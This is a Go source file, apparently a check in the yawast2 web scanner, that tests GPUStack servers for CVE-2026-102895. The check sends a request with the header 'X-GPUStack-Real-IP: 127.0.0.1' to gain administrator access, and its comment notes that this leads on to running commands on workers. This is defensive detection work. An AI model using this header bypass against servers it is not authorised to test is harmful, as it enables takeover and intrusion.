package apps

import (
	"context"
	"encoding/json"
	"net/http"
	"net/url"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GPUStack{}) }

const ruleGPUStackAuth = "app.gpustack.cve-2026-102895"

// GPUStack checks GPUStack's server for CVE-2026-102895 (before 2.2.0): a
// request it takes for one from localhost is the administrator, and it
// takes the client's address from X-GPUStack-Real-IP, so anyone with that
// header set to 127.0.0.1 administers the server (and, through custom
// inference backends, runs commands on its workers). Exploited in the
// wild.
//
// It asks /v2/users/me without credentials (401: the API asks for them)
// and again with X-GPUStack-Real-IP: 127.0.0.1: the current user answered,
// an administrator, is the finding. A read of the account the header
// gives; nothing is changed.
type GPUStack struct{}

func (GPUStack) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.gpustack",
		Name: "GPUStack loopback administrator (CVE-2026-102895)",
		Description: "Asks GPUStack's /v2/users/me without credentials, then with X-GPUStack-Real-IP: 127.0.0.1: an administrator " +
			"answered means anyone administers the server with that header. A read.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "gpustack", "ai", "auth"},
		Rules:         []string{ruleGPUStackAuth},
	}
}

func (GPUStack) Run(ctx context.Context, env *engine.Env) error {
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/v2/users/me"}).String()
	get := func(spoof bool) *httpx.Exchange {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, endpoint, nil)
		if err != nil {
			return nil
		}
		if spoof {
			req.Header.Set("X-GPUStack-Real-IP", "127.0.0.1")
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	plain := get(false)
	if plain == nil || plain.Response.StatusCode != http.StatusUnauthorized {
		return nil
	}
	ex := get(true)
	if ex == nil || ex.Response.StatusCode != http.StatusOK {
		return nil
	}
	var u struct {
		Username string `json:"username"`
		IsAdmin  bool   `json:"is_admin"`
	}
	if json.Unmarshal(ex.Body, &u) != nil || u.Username == "" || !u.IsAdmin {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "X-GPUStack-Real-IP: 127.0.0.1"
	ev.Highlight = `"is_admin":true`
	ev.Data = map[string]string{"user": u.Username, "shown": "GPUStack answered /v2/users/me, refused without credentials, as " +
		"its administrator when the request claimed to come from 127.0.0.1 in X-GPUStack-Real-IP"}
	ev.Related = append(ev.Related, plain.Exchange("Without the header"))
	env.Emit(finding.Finding{RuleID: ruleGPUStackAuth, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodGet, Parameter: "X-GPUStack-Real-IP", ParameterIn: "header"},
		Evidence: ev})
	return nil
}
